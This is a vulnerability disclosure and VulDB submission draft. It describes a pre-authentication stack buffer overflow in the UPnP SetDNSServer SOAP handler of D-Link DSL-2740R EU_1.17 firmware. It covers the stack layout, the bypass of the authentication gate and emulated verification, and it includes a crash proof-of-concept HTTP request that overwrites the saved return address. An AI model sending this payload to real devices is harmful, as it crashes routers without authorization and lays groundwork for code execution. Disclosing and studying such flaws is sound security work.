# [CVE-TBD] D-Link DSL-2740R RevA EU_1.17 Buffer Overflow - Out-of-bounds Write (CWE-787)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2740R RevA
- Version or Commit: EU_1.17
- Vulnerability: Buffer Overflow - Out-of-bounds Write (CWE-787)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A stack-based buffer overflow vulnerability was discovered in D-Link DSL-2740R firmware EU_1.17. The UPnP SOAP control endpoint /UD/ dispatches a SetDNSServer action to the handler FUN_8016c21c, which copies attacker-controlled request data into fixed-size stack buffers without any length validation. Two independent paths overflow the frame: a record array at $sp+104 is filled with a 16-byte stride while the record index is never bounded (the 3rd record passes over the saved return address at $sp+140), and the NewDNSServers value is copied into a 64-byte stack buffer with an unbounded strcpy(), so a token of 100 characters reaches the saved return address. The argument descriptor declares maxlen=64 but that field is never read by any code in the image, so the effective ceiling is the token scanner's 1024-byte limit. Reproduction: an unauthenticated POST to /UD/ with the SOAPAction value "urn:schemas-upnp-org:service:WANPPPConnection:1#SetDNSServer" and a NewDNSServers element of 100 characters; in a Unicorn MIPS32 harness built from the real firmware, the saved return-address slot is overwritten with the supplied bytes (measured 0x39393939 for an all-9 payload) and control transfers to an attacker-influenced address. The handler runs before the authentication gate: the request state machine executes the URI resolver in state 7 while the authentication gate FUN_801a03cc only runs in state 8, and that gate has exactly one call site in the whole image. Driving the real state machine confirms SOAP is reached at state 7 with the gate never entered. An attacker with access to the device's HTTP management port needs no credentials; the demonstrated consequence is loss of availability (crash) and the primitive is a control-flow hijack, with code execution plausible because the firmware has no stack canary, no ASLR and no PIE, though RCE was not demonstrated on physical hardware. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H (6.5).
```

---

## Technical Disclosure

# CVE-TBD: Pre-Authentication Stack Buffer Overflow in D-Link DSL-2740R UPnP `SetDNSServer` SOAP Handler

## Summary

A stack-based buffer overflow vulnerability was discovered in D-Link DSL-2740R
firmware EU_1.17. The UPnP SOAP control endpoint `/UD/` exposes a `SetDNSServer`
action whose handler copies attacker-controlled request data into fixed-size
stack buffers without any length validation. Two independent overflow paths
exist: an unbounded record-array copy and an unbounded `strcpy()` of the
`NewDNSServers` value. The vulnerable handler executes **before** the web
server's authentication gate, so an unauthenticated attacker who can reach
the device's HTTP port can corrupt the saved return address.

## Affected Product

- Vendor: D-Link
- Product: DSL-2740R (RevA, EU revision) — DSL-2740R/EU
- Firmware: EU_1.17 (build date 2015-01-15)
- Hardware: TrendChip TC3162 (MIPS32 big-endian), ThreadX RTOS
- Embedded HTTP server: Allegro RomPager 4.07

**Version note.** The DSL-2740R product line has been declared end-of-life by
the vendor and no longer receives firmware updates. EU_1.17 is the firmware
image that was analysed; it is one of the last publicly available EU revisions.
The vendor should confirm whether any later EU build exists.

## Vulnerability Details

- Type: Stack-based Buffer Overflow (CWE-121) / Out-of-bounds Write (CWE-787)
- Affected binary: monolithic firmware image `blk_B4A33_3283468.bin`
 (3,283,468 bytes, VMA base `0x80020000`)
- Affected function: `FUN_8016c21c` — the `SetDNSServer` action handler
- Dispatch table entry: `0x803238c0`
- Stack frame size: 144 bytes

### Stack layout

| Object | Location |
|---|---|
| DNS string buffer `local_68[64]` | `$sp+40` … `$sp+103` |
| Record array `auStack_28[32]` | `$sp+104` … `$sp+135` |
| Saved `$fp` | `$sp+136` |
| **Saved `$ra`** | **`$sp+140`** |

### Path A — unbounded record-array copy

The handler assembles an array of fixed-size records from the request. Each
record is written with a 16-byte stride and the record index is never bounded:

```c
memcpy(auStack_28 + iVar6 * 0x10, seg, seglen); /* iVar6 has no upper bound */
```

Because the array begins at `$sp+104`:

| Record | Destination | Effect |
|---|---|---|
| #0 | `$sp+104` | within the 32-byte array |
| #1 | `$sp+120` | within the 32-byte array |
| **#2** | **`$sp+136`** | **overwrites saved `$fp`** |
| **#3** | **`$sp+152`** | **passes over saved `$ra`** |

### Path B — unbounded `strcpy()` of `NewDNSServers`

The DNS server string is copied into a 64-byte stack buffer with a plain,
unbounded `strcpy()`:

```c
undefined1 local_68 [64]; /* $sp+40 */
FUN_8025c7d0(local_68, uVar5); /* strcpy — no length check */
```

Measured destination reach:

| Token length | Bytes written | Reaches |
|---|---|---|
| 63 | 64 | exactly fills the buffer |
| **64** | **65** | **first byte out of bounds** |
| 96 | 97 | saved `$fp` |
| **100** | **101** | **saved `$ra`** |

### Why the declared `maxlen` does not prevent the overflow

The SOAP argument descriptor for `NewDNSServers` (table base `0x802a9f90`,
stride `0x28`) carries a `maxlen` field of `0x40` (= 64) at offset `+0x14`.
That field is **never read by any code**:

1. The entire descriptor table region `0x802a9f00..0x802aa100` has **zero code
 references** in the image (verified with a corrected `lui`/`addiu` scanner
 and cross-checked against a known reference).
2. Across all SOAP code regions there are 15 unsigned-halfword loads at offset
 `+0x14`, and every one of them is used either as a table-terminator test, a
 flag-bit test (`andi ...,2`), a non-zero test, or is a stack-relative local —
 **none is used as a copy-length limit**.

The effective ceiling on the value is therefore the token scanner's internal
1024-byte limit, not the declared 64.

## Pre-Authentication Reachability

The RomPager request state machine (`FUN_80157c90`) dispatches:

- **state 7** → `FUN_8019feb0` (URI resolver; the SOAP handler is invoked from
 inside this call)
- **state 8** → `FUN_801a03cc` (the authentication gate)

Inside `FUN_8019feb0` the resolver call happens **before** the state is set to 8:

```asm
0x8019fee4 ori $v1,$zero,8 ; prepare next state = 8
0x8019feec jal 0x8019ff10 ; resolver — SOAP handler runs inside
0x8019fef0 sw $v1,10636($s0) ; only now set state = 8
```

The URI classifier (`FUN_801a0210`) sets class 7 when the request path begins
with `UD`, and the resolver (`FUN_8019ff18`) branches to the SOAP entry:

```asm
0x8019ffd0 addiu $v1,$v1,-7
0x8019ffd4 beq $v1,$zero,0x801a0158
0x801a0158 jal 0x801653f4 ; SOAP entry
```

Neither the SOAP entry `FUN_801653f4` nor anything in its call tree references
the access check `FUN_8014d048` or the gate `FUN_801a03cc`. The gate itself has
exactly **one** call site in the whole image (`0x80157e4c`, in the state-8
branch).

Measured result of driving the real state machine:

```
state 7 + URI "UD/control" -> SOAP entry hit: True auth gate hit: False
state 8 -> SOAP entry hit: False auth gate hit: True
state 7 + URI "index.html" -> SOAP entry hit: False (control)
```

## Proof of Concept (non-destructive)

The following request is non-destructive: it only exercises the parser path and
does not modify device configuration, does not flash firmware, and leaves no
persistence. It is intended for an isolated lab device.

```http
POST /UD/ HTTP/1.1
Host: <ROUTER_IP>
SOAPAction: "urn:schemas-upnp-org:service:WANPPPConnection:1#SetDNSServer"
Content-Type: text/xml
Content-Length: <n>

<?xml version="1.0"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"
 SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <SOAP-ENV:Body>
 <u:SetDNSServer xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1">
 <NewDNSServers>AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA</NewDNSServers>
 </u:SetDNSServer>
 </SOAP-ENV:Body>
</SOAP-ENV:Envelope>
```

The `NewDNSServers` payload above is 100 `A` characters. No credentials or
session cookie are sent.

### Expected vs observed

- Control input (e.g. `8.8.8.8`, well under 64 bytes): request completes
 normally, handler returns.
- Over-long input: in the emulated control-flow harness built from the real
 firmware image, the saved return-address slot is overwritten with the
 attacker-supplied bytes (measured value `0x39393939` for an all-`9` payload),
 and the process subsequently jumps to an attacker-influenced address.

### Dynamic verification method

The handler was executed with Unicorn Engine (MIPS32 big-endian) using the real
firmware code, with only libc-style leaf calls stubbed. Results:

- Boundary sweep: token length 63 completes normally; 64 is the first
 out-of-bounds byte; 100 reaches saved `$ra`.
- Record-array sweep: the 3rd record overwrites the saved `$ra` slot.
- Full PoC writes `0xdeadbeef` into saved `$fp` and `0xcafebabe` into saved
 `$ra`, both read back from the stack after the handler returns.
- Independently reproduced on a second machine (Unicorn 2.1.4, Python 3.12.3).

## Impact

- Precondition: network access to the device's HTTP management port (LAN side
 by default; WAN side only if remote management is enabled).
- No credentials are required.
- The saved return address is attacker-controlled, so the immediate
 consequence is reliable process crash / denial of service, and the primitive
 is a control-flow hijack. On MIPS32 with no stack canary, no ASLR and no PIE
 in this firmware, this is a strong basis for code execution; full remote code
 execution was **not** demonstrated against physical hardware in this
 research and is therefore not claimed.
- The device may reboot or the HTTP service may become unavailable until
 power-cycled.

## CVSS 3.1

Primary (conservative, scored on what was demonstrated):

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H
= 6.5 (Medium)
```

Justification: adjacent-network attack, no privileges, no user interaction; the
demonstrated consequence is loss of availability (crash) via full control of the
saved return address.

If remote code execution is subsequently demonstrated on physical hardware, the
vector should be raised to:

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
= 8.8 (High)
```

## Discovery

Vendor notified: pending.
CVE requested via VulDB CNA.

## Proof of Concept

See the poc file(s) in this directory.
